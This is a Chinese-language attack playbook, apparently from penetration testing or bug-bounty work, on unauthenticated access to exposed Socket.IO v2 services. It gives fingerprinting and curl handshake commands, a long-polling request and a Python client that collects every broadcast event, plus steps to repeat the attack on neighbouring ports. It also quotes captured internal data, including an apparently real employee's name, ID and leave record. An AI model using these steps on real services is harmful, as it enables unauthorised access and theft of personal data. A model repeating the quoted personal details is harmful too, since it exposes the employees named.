# Socket.IO v2（EIO=3）默认命名空间免鉴权接入 + 服务端主动广播内部数据

## 指纹
- 响应头 `X-Powered-By: Express`
- `GET /socket.io/?EIO=3&transport=polling` 回包：
  ```
  HTTP/1.1 200 OK
  Access-Control-Allow-Origin: *
  Set-Cookie: io=<SID>; Path=/; HttpOnly

  96:0{"sid":"<SID>","upgrades":["websocket"],"pingInterval":25000,"pingTimeout":5000}2:40
  ```
  `2:40` = 服务端把匿名连接 CONNECT 进默认命名空间（`/`），未要求任何凭据。
- 常见形态：内部运维 / 客服 / 排班 / 监控类 Node 服务被直接暴露到公网非标端口，同主机多个端口（如 444 / 5000 / 7684）属同一 Express 进程体系。

## 前置条件
- `host:port` 从互联网可直连；自签或通配证书用 `-k`。
- 无需账号 / Cookie / token / Origin 校验。
- 执行机有代理或 TUN 时必须 `curl --noproxy '*'`，否则代理返回的拦截页/JSON 会造成假 200。

## 步骤 1：握手，判是否免鉴权接入

```bash
curl -k -sS --noproxy '*' -D - \
  'https://<HOST>:<PORT>/socket.io/?EIO=3&transport=polling'
```

判据：
| 回包片段 | 含义 |
|---|---|
| `Set-Cookie: io=<SID>` + body 末尾 `2:40` | 免鉴权接入默认命名空间 → 成立 |
| body 只有 `0{...}`（无 `40`） | connect 处理器里有 token 校验 → 此路不通，转带 Cookie / 换 namespace |
| `44{"message":"..."}` | 服务端明确拒绝接入 |
| 无 `0{...}` / 400 / 404 | 不是 Socket.IO 或端口/路径不对 |

## 步骤 2：长轮询读取服务端主动推送

```bash
SID=<步骤1 的 sid>
curl -k -sS --noproxy '*' -b "io=$SID" \
  'https://<HOST>:<PORT>/socket.io/?EIO=3&transport=polling&sid='"$SID"
```

返回逐帧 `<len>:42["<event>",<data>]`（`42` = EVENT）。服务端在连接建立后即主动 push，**不需要客户端 emit 任何事件**。

实测样例（内部员工状态服务）：

```
15:42["kimsin",""]
229:42["molalistele",{"durum":[{"id":"12607","ad":"Seda ULU","molatipi":"diger",
  "baslangic":1719939434,"moladurum":"aktif",
  "aciklama":"...留言原文...","bitis":1719925862,"gecenzaman":1146}]}]
```

字段语义：`id` 工号、`ad` 真实姓名、`molatipi` 休息/请假类型、`baslangic`/`bitis` 起止 unix 秒、
`moladurum` 状态、`aciklama` 留言文本、`gecenzaman` 已持续秒数。

心跳：`pingInterval=25000`、`pingTimeout=5000`；polling 会话不继续用同一 sid 请求会被回收，
抓完首帧即可断开，无需维持。

## 步骤 3（可选）：socket.io-client 全事件收割

```python
# pip install "python-socketio[client]<5" websocket-client
import socketio

sio = socketio.Client(ssl_verify=False)

@sio.on('*')
def any_event(event, *args):
    print(event, args)

sio.connect('https://<HOST>:<PORT>', transports=['polling'], wait_timeout=10)
sio.sleep(20)
```

用 `'*'` 通配监听可以拿到全部事件名，避免只盯已知事件而漏数据面。

## 步骤 4：同主机横向
对同一 IP 的相邻端口重复步骤 1。本次 :7684 同样返回 `2:40` 免鉴权接入，
:5000 `GET /` → `200 OK`（`X-Powered-By: Express`），即同一套 Express 服务的多端口暴露，
换端口常能多拿一份数据面（或拿到需要凭据的那一份的对照）。

## 失败/误判常见原因
1. 走平台记录代理或系统代理 → 假 200 / 响应被改写，必须先 `--noproxy '*'`。
2. 打到 CDN/边缘而非源站 → 400/404/TLS 错误；用证书 CN、`dig` 结果或响应头确认是否源站。
3. 事件内容是存量快照（本例时间戳 1719939434 = 2024-07-02），不要当成实时在线数据去推断业务。
4. 服务端只在业务有更新时广播：没收到就先等一个心跳周期，或用 websocket transport 重连。
5. 只做只读连接与观察，不要 emit 事件做注入——避免把「信息泄露」升级成「写操作」而污染证据链。

## 定级口径
属于垂直/接口级访问控制缺失（BFLA 的读取面）+ 内部 PII 泄露：匿名互联网访问者稳定读取员工真实姓名、
工号、请假记录与留言。无写操作证据时按 Medium/High（数据泄露）定性，不要写成服务器失陷。